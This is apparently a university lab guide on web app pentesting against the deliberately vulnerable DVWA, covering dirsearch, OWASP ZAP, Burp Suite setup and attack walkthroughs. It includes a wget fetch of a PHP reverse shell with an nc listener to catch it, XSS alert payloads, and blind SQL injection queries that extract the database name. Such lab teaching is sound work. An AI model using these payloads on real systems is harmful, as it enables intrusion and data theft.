## Browser Setup 
### Useful Extensions
* **FoxyProxy** - FoxyProxy is an advanced proxy management tool that is used for redirecting HTTP requests from Firefox to BurpSuite for analysis
* **Wapplyzer** - Wapplyzer is used for identifying the technology stack used in web applications
* **RetireJS** - RetireJS is used for scanning websites for any known vulnerabilities in Javascript (JS) libraries used in the application <br>
  
***Optional***
* **Cookie Editor** - Cookie-Editor allows you to create, edit and delete a cookie for the web applications.
    
## Enumeration 
### dirsearch 
`dirsearch` gives users the opportunity to perform a complex web content discovering, with many vectors for the wordlist, high accuracy, impressive performance, advanced connection/request settings, modern brute-force techniques and nice output.

```
dirsearch -u http://192.168.56.110:8080
```

Use the command below to exclude/filter any error codes to not show in the output, for example to filter HTTP error codes 403, 404. 
```
dirsearch -u http://192.168.56.110:8080 -x 403,404
```

### OWASP ZAP
**Configuring ZAP Setup**
* Launch ZAP and Click on the `+` tab to open up the scripts tab<br>
  ![zap-scripts](img/zap-scripts.png)<br>

  Right click on **Authentication** row and select **New Script**<br>
  ![zap--auth-script](img/zap-auth-script.png)<br>

  Fill in the dialog box with information given below. The click on **Save**.
  - Script Name: **DVWA Auth**
  - Type: **Authentication**
  - Script Engine: **Oracle Nashorn**
  - Load on Start: **Enabled**
  
* A new tab called Script Console is opened which is where we will place the following code.
  ```
  function authenticate(helper, paramsValues, credentials) {
    var loginUrl = paramsValues.get("Login URL");
    var csrfTokenName = paramsValues.get("CSRF Field");
    var csrfTokenValue = extractInputFieldValue(getPageContent(helper, loginUrl), csrfTokenName);
    var postData = paramsValues.get("POST Data");
    postData = postData.replace('{%username%}', encodeURIComponent(credentials.getParam("Username")));
    postData = postData.replace('{%password%}', encodeURIComponent(credentials.getParam("Password")));
    postData = postData.replace('{%' + csrfTokenName + '%}', encodeURIComponent(csrfTokenValue));
    var msg = sendAndReceive(helper, loginUrl, postData);
    return msg;
  }
  function getRequiredParamsNames() {
    return [ "Login URL", "CSRF Field", "POST Data" ];
  }
  function getOptionalParamsNames() {
    return [];
  }
  function getCredentialsParamsNames() {
    return [ "Username", "Password" ];
  }
  function getPageContent(helper, url) {
    var msg = sendAndReceive(helper, url);
    return msg.getResponseBody().toString();
  }
  function sendAndReceive(helper, url, postData) {
    var msg = helper.prepareMessage();
    var method = "GET";
    if (postData) {
        method = "POST";
        msg.setRequestBody(postData);
    }
    var requestUri = new org.apache.commons.httpclient.URI(url, true);
    var requestHeader = new org.parosproxy.paros.network.HttpRequestHeader(method, requestUri, "HTTP/1.0");
    msg.setRequestHeader(requestHeader);
    helper.sendAndReceive(msg);
    return msg;
  }
  function extractInputFieldValue(page, fieldName) {
    // Rhino:
    //var src = new net.htmlparser.jericho.Source(page);
    // Nashorn:
    var Source = Java.type("net.htmlparser.jericho.Source");
    var src = new Source(page);
    var it = src.getAllElements('input').iterator();
    while (it.hasNext()) {
        var element = it.next();
        if (element.getAttributeValue('name') == fieldName) {
            return element.getAttributeValue('value');
        }
    }
    return '';
  }
  ```
* Go back to the **Sites** tab and double click on **Default Context** to bring up the Context dialog box <br>
  ![zap-context](img/zap-context.png) <br>
 Click on the **Add** button and enter in the context `\Qhttp://192.168.56.110:8080/\E.*`which is a regular expression andClick the **Add** button

* Similarly Go to **Exclude from Context** and add in the 3 entries as shown below
  ```
  \Qhttp://192.168.56.110:8080/login.php\E
  \Qhttp://192.168.56.110:8080/logout.php\E
  \Qhttp://192.168.56.110:8080/setup.php\E
  ```
* Go to **Authentication** section 
  - Change from **Manual Authentication** to **Script-based Authentication**. Select the **DVWA Auth** script and click on **Load** button
  - After clicking on **Load** button, you will see some new fields. The **Login URL, CSRF** Field and **Post Data** fields which are specified by the authentication script that we created earlier in the `getRequiredParamsNames()` function. Fill in the fields with the values below. 
    - Login URL: `http://192.168.56.110:8080/login.php`
    - CSRF Field: `user_token`
    - POST Data: `username={%username%}&password={%password%}&Login=Login&user_token={%user_token%}`
    - Regex pattern identified in Logged in response messages: `\Q<a href="logout.php">Logout</a>\E`
    - Regex pattern identified in Logged out response messages: `(?:Location: [./]*login\.php)|(?:\Q<form action="login.php" method="post">\E)`
* Go to the **Users** section and click on the **Add** button. Add in the administrator login as shown below.
  - Username : **admin**
  - Password : **password**

  > Provide a **User Name** to store the credentials for example **admin**

* Go to **Forced User** section and ensure that **admin** user that we have created above is selected and click **OK** button. 

### Vulnerablity Scanning 
* Ensure you enable Forced User by clicking on the Forced User icon in the toolbar
  ![zap-forced-user](img/zap-forced-user.png)

* [Optional] And at the bottom panel, click on the `+` icon to add in the Output and Spider tabs
 ![zap-output](img/zap-output.png)

* Select **Automated Scan** and enter the following details
  * URL to Attack: `http://192.168.33.110:8080/`
  * Use traditional spider: `Enabled`
  * Use ajax spider: `Enabled`
  
* Click **Attack** to perform a vulnerability scan on the web applicaiton. **Alerts** Tab contain the list of vulnerabilities identified by OWASP ZAP

## BurpSuite 
The Burp Suite is used to perform Web application pen-testing and security inspecting. We focus on the free version which is pre-installed in the Kali Operating System. 
The Burp Suite can act as an interrupting proxy and also captures traffic between an internet browser and a web server.

**Setup the Proxy**
First, start the Burp Suite and check the options under the **Options** sub-tab.
* Ensure IP is `127.0.0.1` IP and the port is `8080`.
* Ensure that the Intercept is `ON`.
* Open Firefox and click on the **FoxyProxy** extension. Go to the **Options** tab, Click on **+ Add** option and enter the following details
  * Title : `Burp`
  * ProxyType: `HTTP` 
  * Proxy IP address: `127.0.0.1` 
  * Port: `8080`
  > Proxy IP and Port should match with IP address and Port in BurpSuite
* After the proxy setup, upon entering the URL `http://192.168.56.110:8080/` in the URL bar of the browser. We can observe that the requests are captured by Burp Suite before sending to the web server.
* In the **Burp Suite**, we can see request options. Click **forward** to send the request to web server.
  
The other tabs in the Burpsuite are 
* **Intruder**: It is used to perform automated requests and brute forces on pages with customizable payloads.
* **Repeater**: It is used to control and divert all requests for inspection and replay attacks.
* **Comparer** and **decoder**: Both are utilized for misc purposes during a penetration test for example to compare request/responses, URLencode/decode and Base64 encode operations.
* **Extender**: Allows to easily install cusotm plugins to get customize the functionality of burpsuite.

## Common Web Vulnerabilities

**File Upload**
File upload vulnerabilities are when a web server allows users to upload files to its filesystem without sufficiently validating things like their name, type, contents, or size. Failing to properly enforce restrictions on these could mean that even a basic image upload function can be used to upload arbitrary and potentially dangerous files instead. 

**Tutorial**
* Enter the URL `http://192.168.56.110:8080/vulnerabilities/upload/` <br>
  ![dvwa-upload](img/dvwa-upload.png)
* Download the malicious [PHP file](https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/master/php-reverse-shell.php) and save it as `php-shell.php` in Kali machine using the command below 
  ```
  wget https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/master/php-reverse-shell.php -O php-shell.php
  ```
  In the `php-shell.php` file edit the IP address to match with Kali IP address `192.168.56.11` and Save the file
* Upload the malicious PHP file in the web portal and observe the uploaded file path is shown as output <br>
  ![dvwa-upload-path](img/dvwa-upload-path.png)
* Since our php file establishes a reverse connection at port 1234 to Kali machine we open the port `1234` using the command below in the terminal 
  ```
  nc -nlvp 1234
  ```
* Enter the URL `http://192.168.56.110:8080/vulnerabilities/hackable/uploads/php-shell.php` and observe that our file is executed in the server and we have received a reverse connection in the terminal<br>
  ![dvwa-rev-shell](img/dvwa-rev-shell.png)

**Cross-Site Scripting (XSS)** <br>
Cross-site scripting (also known as XSS) is a web security vulnerability that allows an attacker to compromise the interactions that users have with a vulnerable application. It allows an attacker to circumvent the same origin policy, which is designed to segregate different websites from each other. <br>

There are three main types of XSS attacks. These are:
* ***Reflected XSS***, where the malicious script comes from the current HTTP request.
* ***Stored XSS***, where the malicious script comes from the website's database.
* ***DOM-based XSS***, where the vulnerability exists in client-side code rather than server-side code.

XSS Payload list: [Payload-list](https://raw.githubusercontent.com/payloadbox/xss-payload-list/master/Intruder/xss-payload-list.txt)

**Tutorial**
* Enter the URL `http://192.168.33.110:8080/vulnerabilities/xss_r/`
* In the text feild enter the html tag for javascript as `<script>alert('tic4301')</script>`
  Observse that when **Submit** button is clicked a pop up window with **tic4301** appears. <br>
  ![dvwa-xss](img/dvwa-xss.png)
* Enter the URL `http://192.168.33.110:8080/vulnerabilities/xss_s/`
* Notice that the in the **Name** field we cannot enter the javascript html tag as above. Hence we enter any random string as Name and in message enter the html tag for javascript as `<script>alert('tic4301')</script>`
  * Observse that when **Submit** button is clicked a pop up window with **tic4301** appears.
  * Notice that when we visit the page `http://192.168.33.110:8080/vulnerabilities/xss_r/` the alert window pop up. Since our malicious input is stored in the web application it is called Stored XSS.<br>
  ![dvwa-s-xss](img/dvwa-s-xss.png)
  
**SQL Injection**
SQL injection (SQLi) is a web security vulnerability that allows an attacker to interfere with the queries that an application makes to its database. It generally allows an attacker to view data that they are not normally able to retrieve. This might include data belonging to other users, or any other data that the application itself is able to access.

SQL Injection Payload list: [Payload-list](https://raw.githubusercontent.com/payloadbox/sql-injection-payload-list/master/Intruder/exploit/Auth_Bypass.txt)

**Blind SQL Injection**
Blind SQL injection arises when an application is vulnerable to SQL injection, but its HTTP responses do not contain the results of the relevant SQL query or the details of any database errors.

**Tutorial**
* Proceed to the SQL Injection (Blind) page.If we type in `1` into the form box then and hit **Submit**. <br>
  ![dvwa-sql](img/dvwa-sql.png)
  And if we input any arbitrary number.<br>
  ![dvwa-sql-err](img/dvwa-sql-err.png)

> To check for a SQL vulnerability we need a positive result after we put in our query. So we can Use **User ID is MISSING from the database** as a False result and **User ID exists in the Database** as a positive one. Then we can try to input our test code. In this case it will be `1′ or 1=1 — -`

* When we enter `1′ or 1=1 — -` we get a positive result from our test and this confirms that the form is vulnerable to Blind SQL Injection.

**Enumerate MySQL Database name via Blind SQL**
> In order to determine how many letters are in the database name we must first identify a command that can do this and then compare the output to 1, 2, 3, 4… until we get the correct length.

* When we enter the input `1' and length(substr((select database()),1)) = 1 -- -`, it fails. <br>
  ![dvwa-sql-length-err](img/dvwa-sql-length-err.png) <br>
 If we keep trying for random numbers for query `1' and length(substr((select database()),1)) = 4 -- -` it works <br>
  ![dvwa-sql-length](img/dvwa-sql-length.png) <br>
  The database has **4 letters** in its name

> The explanation of query is as follows, <br>
> * **select database()** – Shows the name of the database
> * **substr((select database()),1)** – substr extracts a substring from a string. In this case it extracts the full database name.
> * **length(substr((select database()),1))** – Obtains the number of characters in the substring aka the name of database.

> In order to get the Database name we need to try all the letters one at a time until we have the full name. 
* When we enter the input `1' and substring((select database()),1,1) = 'a' -- -`, it fails. But when you enter `1' and substring((select database()),1,1) = 'd' -- -` you should see a positive result in the page.
* Repeat the process until you have all 4 letters in the database name.
  * Queries for other letters
    ```
    1' and substring((select database()),2,1) = 'v' -- -
    1' and substring((select database()),3,1) = 'w' -- -
    1' and substring((select database()),4,1) = 'a' -- -
    ```
The database name is **dvwa**


# Extra Mile (Not Assignemnt)
Enter the url `http://192.168.56.110:3000` to access the Juice shop web application (Intentionally designed vulnerable web application). Identify the vulnerabilities and exploit them for practicing on modren web application vulnerabilities. 

* Walkthrough available [here](https://pwning.owasp-juice.shop/appendix/solutions.html) for juice shop vulnerabilities


## References
* [OWASP ZAP DVWA](https://www.zaproxy.org/faq/details/setting-up-zap-to-test-dvwa/)
* [Burp Suite Pentesting Methodology](https://portswigger.net/burp/documentation/desktop/penetration-testing)
* [Cross Site Scripting](https://portswigger.net/web-security/cross-site-scripting)
* [SQL Injection](https://portswigger.net/web-security/sql-injection)
* [File Upload](https://portswigger.net/web-security/file-upload)